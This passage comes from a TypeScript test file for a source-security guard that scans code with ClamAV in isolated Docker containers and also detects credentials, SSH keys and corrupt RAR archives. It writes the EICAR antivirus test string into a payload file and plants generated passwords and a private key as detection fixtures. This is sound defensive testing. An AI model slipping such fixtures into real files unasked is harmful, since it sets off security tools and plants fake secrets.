  const root = await mkdtemp("/tmp/br-rar-multipart-");
  try {
    await mkdir(`${root}/out`);
    const archive = `${root}/source.rar`;
    expect((await command(["python3", "-c", "import sys,pathlib,binascii; b=bytearray(pathlib.Path(sys.argv[1]).read_bytes()); b[16]|=1; b[8:12]=(binascii.crc32(b[12:23])&0xffffffff).to_bytes(4,'little'); pathlib.Path(sys.argv[2]).write_bytes(b)", path.join(import.meta.dir, "fixtures/source-security.rar"), archive], root)).code).toBe(0);
    await expect(extractArchive(archive, `${root}/out`)).rejects.toThrow("Archive unreadable");
    expect(await readdir(`${root}/out`)).toEqual([]);
  } finally { await rm(root, { recursive: true, force: true }); }
});

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("a specific antivirus signature remains blocked when the scanner later times out", async () => {
  const { guardContainer } = await import("../src/runner/source-security");
  const { mkdtemp, rm } = await import("node:fs/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-partial-antivirus-");
  try {
    await Bun.write(`${root}/fixture.txt`, "inert fixture");
    const signatures = path.resolve(process.env.SOURCE_GUARD_SIGNATURES || path.join(import.meta.dir, "../../../.data/clamav"));
    const result = await guardContainer(["-v", `${root}:/src:ro`, "-v", `${signatures}:/var/lib/clamav:ro`, "--", "-c", `import runpy,subprocess
original = subprocess.run
def scan(args, **kwargs):
    if args[0] == 'clamscan' and '--recursive' in args:
        kwargs['stdout'].write(b'/src/fixture.txt: Test.Specific.Signature FOUND\\n')
        kwargs['stdout'].flush()
        raise subprocess.TimeoutExpired(args, 45)
    return original(args, **kwargs)
subprocess.run = scan
runpy.run_path('/guard/scan.py', run_name='__main__')`], root);
    expect(result.code).toBe(0);
    const report = JSON.parse(result.log);
    expect(report.complete).toBe(false);
    expect(report.issues).toContain("clamav unavailable, timed out or returned an invalid report.");
    expect(report.findings).toContainEqual(expect.objectContaining({ kind: "malware", rule: "Test.Specific.Signature", path: "fixture.txt" }));
    expect(securityDecision(report.findings, report.complete)).toBe("BLOCKED");
  } finally { await rm(root, { recursive: true, force: true }); }
}, 30_000);


test.skipIf(!process.env.DOCKER_TESTS)("guard extraction and scanning work with a private worker-owned directory", async () => {
  const { guardContainer } = await import("../src/runner/source-security");
  const { mkdtemp, mkdir, rm, stat } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-guard-owner-");
  try {
    const out = `${root}/out`;
    await mkdir(out, { mode: 0o700 });
    const result = await guardContainer(["-v", `${out}:/out`, "--", "-c", "import os,pathlib; pathlib.Path('/out').chmod(0o700); pathlib.Path('/out/owned').write_text(str(os.getuid()))"], root);
    expect(result.code, result.log).toBe(0);
    const uid = process.getuid?.();
    if (uid) expect((await stat(`${out}/owned`)).uid).toBe(uid);
    expect(await Bun.file(`${out}/owned`).text()).not.toBe("0");
  } finally { await rm(root, { recursive: true, force: true }); }
}, 30_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("long dotted source lines finish scanning and credentials at the end are still detected", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdtemp, writeFile, rm } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-long-source-");
  try {
    await writeFile(`${root}/benign.ts`, `export const route = "${"a.".repeat(32768)}";\n`);
    await writeFile(`${root}/main.ts`, `export const route = "${"a.".repeat(32768)}"; const password = "${randomBytes(24).toString("hex")}";\n`);
    const report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    expect(report.findings).toContainEqual(expect.objectContaining({ path: "main.ts", kind: "secret", rule: "credential-literal" }));
    expect(report.findings.some(f => f.path === "benign.ts")).toBe(false);
  } finally { await rm(root, { recursive: true, force: true }); }
}, 75_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("validated OpenSSH public keys pass but malformed or mixed private content still warns", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { generateKeyPairSync } = await import("node:crypto");
  const { mkdtemp, writeFile, rm } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-ssh-public-");
  const field = (value: Buffer) => { const size = Buffer.alloc(4); size.writeUInt32BE(value.length); return Buffer.concat([size, value]); };
  const { publicKey, privateKey } = generateKeyPairSync("ed25519");
  const wire = Buffer.concat([field(Buffer.from("ssh-ed25519")), field(publicKey.export({ format: "der", type: "spki" }).subarray(-32))]).toString("base64");
  const publicText = `ssh-ed25519 ${wire} disposable-public-fixture\n`;
  try {
    await writeFile(`${root}/public.key`, publicText);
    const rsa = generateKeyPairSync("rsa", { modulusLength: 2048 }).publicKey.export({ format: "jwk" });
    const modulus = Buffer.from(rsa.n!, "base64url");
    const rsaWire = Buffer.concat([field(Buffer.from("ssh-rsa")), field(Buffer.from(rsa.e!, "base64url")), field(Buffer.concat([Buffer.from([0]), modulus]))]);
    await writeFile(`${root}/rsa.key`, `ssh-rsa ${rsaWire.toString("base64")}\n`);
    for (const [curve, sshCurve] of [["prime256v1", "nistp256"], ["secp384r1", "nistp384"], ["secp521r1", "nistp521"]]) {
      const ec = generateKeyPairSync("ec", { namedCurve: curve! }).publicKey.export({ format: "jwk" });
      const ecWire = Buffer.concat([field(Buffer.from(`ecdsa-sha2-${sshCurve}`)), field(Buffer.from(sshCurve!)), field(Buffer.concat([Buffer.from([4]), Buffer.from(ec.x!, "base64url"), Buffer.from(ec.y!, "base64url")]))]);
      await writeFile(`${root}/${sshCurve}.key`, `ecdsa-sha2-${sshCurve} ${ecWire.toString("base64")}\n`);
    }
    await writeFile(`${root}/invalid.key`, "ssh-ed25519 AAAA invalid\n");
    await writeFile(`${root}/mixed.pem`, publicText + privateKey.export({ format: "pem", type: "pkcs8" }));
    const report = await scanSource(root);
    expect(report.complete, JSON.stringify(report.issues)).toBe(true);
    for (const file of ["public", "rsa", "nistp256", "nistp384", "nistp521"].map(name => `${name}.key`)) expect(report.findings.some(f => f.path === file), file).toBe(false);
    for (const file of ["invalid.key", "mixed.pem"]) expect(report.findings).toContainEqual(expect.objectContaining({ path: file, kind: "sensitive_file" }));
    expect(report.findings).toContainEqual(expect.objectContaining({ path: "mixed.pem", kind: "secret" }));
  } finally { await rm(root, { recursive: true, force: true }); }
}, 90_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("execution reuses owner scans and changed source cannot reuse a clean report", async () => {
  const { scanSource, assertExecutableSource } = await import("../src/runner/source-security");
  const { mkdtemp, writeFile, rm } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-execution-cache-");
  const ownerId = `execution-cache-${randomBytes(16).toString("hex")}`;
  try {
    await writeFile(`${root}/main.ts`, "export const value = 42;\n");
    const initial = await scanSource(root, undefined, ownerId);
    expect(initial.complete, JSON.stringify(initial.issues)).toBe(true);
    let observed = "";
    const repeated = await assertExecutableSource(root, async report => { observed = report.version; }, ownerId);
    expect(repeated.version).toBe(initial.version);
    expect(observed).toBe(initial.version);
    expect(repeated.scanMs).toBeLessThan(5_000);
    await writeFile(`${root}/payload.txt`, 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*');
    await expect(assertExecutableSource(root, undefined, ownerId)).rejects.toThrow("Source security guard does not permit execution");
  } finally { await rm(root, { recursive: true, force: true }); }
}, 120_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("a configured antivirus daemon must be available even with a cached clean report", async () => {
  const { scanSource } = await import("../src/runner/source-security");
  const { mkdtemp, mkdir, writeFile, rm } = await import("node:fs/promises");
  const root = await mkdtemp("/tmp/br-daemon-unavailable-");
  const volume = `br-missing-daemon-${randomBytes(8).toString("hex")}`;
  const { command } = await import("../src/runner/command");
  const previous = process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME;
  try {
    await mkdir(`${root}/source`);
    await writeFile(`${root}/source/main.ts`, "export const value = 42;\n");
    delete process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME;
    const owner = `daemon-missing-${randomBytes(16).toString("hex")}`;
    expect((await scanSource(`${root}/source`, undefined, owner)).complete).toBe(true);
    process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME = volume;
    const report = await scanSource(`${root}/source`, undefined, owner);
    expect(report.complete).toBe(false);
  } finally {
    if (previous === undefined) delete process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME; else process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME = previous;
    await rm(root, { recursive: true, force: true });
    await command(["docker", "volume", "rm", volume], "/tmp");
  }
}, 90_000);

test.skipIf(!process.env.SOURCE_GUARD_TESTS)("private antivirus daemon matches fresh scans and never trusts unavailable or mismatched daemon metadata", async () => {
  const { scanSource, guardImage } = await import("../src/runner/source-security");
  const { command } = await import("../src/runner/command");
  const { mkdtemp, mkdir, writeFile, rm } = await import("node:fs/promises");
  const { setTimeout: sleep } = await import("node:timers/promises");
  const path = await import("node:path");
  const root = await mkdtemp("/tmp/br-daemon-integration-");
  const name = `br-daemon-test-${randomBytes(8).toString("hex")}`;
  const volume = `${name}-socket`;
  const previous = process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME;
  const uid = process.getuid?.(), user = uid ? `${uid}:${process.getgid?.() || 1000}` : "1000:1000";
  const signatures = path.resolve(process.env.SOURCE_GUARD_SIGNATURES || path.join(import.meta.dir, "../../../.data/clamav"));
  try {
    await mkdir(`${root}/source`);
    delete process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME;
    await writeFile(`${root}/source/main.ts`, "export const value = 42;\n");
    const fresh = await scanSource(`${root}/source`);
    expect(fresh.complete, JSON.stringify(fresh.issues)).toBe(true);
    const initialized = await command(["docker", "run", "--rm", "--network=none", "--user=0", "-v", `${volume}:/run/clamav`, "--entrypoint=sh", guardImage, "-c", `chown ${user} /run/clamav && chmod 700 /run/clamav`], root);
    expect(initialized.code, initialized.log).toBe(0);
    const launched = await command(["docker", "run", "-d", "--name", name, "--network=none", "--read-only", "--cap-drop=ALL", "--security-opt=no-new-privileges", "--memory=1g", "--cpus=2", "--pids-limit=64", `--user=${user}`, "--tmpfs", "/tmp:rw,nosuid,noexec,size=64m", "-v", `${signatures}:/var/lib/clamav:ro`, "-v", `${volume}:/run/clamav`, guardImage, "/guard/clamd.py"], root);
    expect(launched.code, launched.log).toBe(0);
    const ready = "/run/clamav/ready.json";
    const isReady = async () => (await command(["docker", "exec", name, "test", "-f", ready], root)).code === 0;
    for (let n = 0; n < 120 && !await isReady(); n++) await sleep(300);
    expect(await isReady(), (await command(["docker", "logs", name], root)).log).toBe(true);
    process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME = volume;
    const owner = `daemon-integration-${randomBytes(16).toString("hex")}`;
    const fast = await scanSource(`${root}/source`, undefined, owner);
    expect(fast.complete, JSON.stringify(fast.issues)).toBe(true);
    expect(fast.version).toBe(fresh.version);
    expect(fast.findings).toEqual(fresh.findings);
    expect(fast.scanMs).toBeLessThan(5_000);
    const identity = (await command(["docker", "exec", name, "cat", ready], root)).log.trim();
    const replaceIdentity = (value: string) => command(["docker", "exec", name, "python3", "-I", "-c", "import pathlib,sys; pathlib.Path(sys.argv[1]).write_text(sys.argv[2])", ready, value], root);
    for (const value of ["invalid-json", JSON.stringify({ ...JSON.parse(identity), policy: "wrong-policy" }), JSON.stringify({ ...JSON.parse(identity), signatures: "wrong-signatures" })]) {
      await replaceIdentity(value);
      const invalid = await scanSource(`${root}/source`, undefined, owner);
      expect(invalid.complete).toBe(false);
    }
    await replaceIdentity(identity);
    await writeFile(`${root}/source/credential.ts`, `export const password = "${randomBytes(24).toString("hex")}";\n`);
    const secret = await scanSource(`${root}/source`, undefined, owner);
    expect(secret.complete, JSON.stringify(secret.issues)).toBe(true);
    expect(secret.findings).toContainEqual(expect.objectContaining({ kind: "secret", path: "credential.ts" }));
    await writeFile(`${root}/source/payload.txt`, 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*');
    const blocked = await scanSource(`${root}/source`, undefined, owner);
    expect(blocked.complete, JSON.stringify(blocked.issues)).toBe(true);
    expect(securityDecision(blocked.findings, blocked.complete)).toBe("BLOCKED");
    expect(blocked.findings).toContainEqual(expect.objectContaining({ kind: "malware", path: "payload.txt" }));
    await command(["docker", "rm", "-f", name], root);
    expect((await scanSource(`${root}/source`, undefined, owner)).complete).toBe(false);
  } finally {
    await command(["docker", "rm", "-f", name], root).catch(() => undefined);
    await command(["docker", "volume", "rm", volume], root);
    if (previous === undefined) delete process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME; else process.env.SOURCE_GUARD_CLAMD_SOCKET_VOLUME = previous;
    await rm(root, { recursive: true, force: true });
  }
}, 150_000);
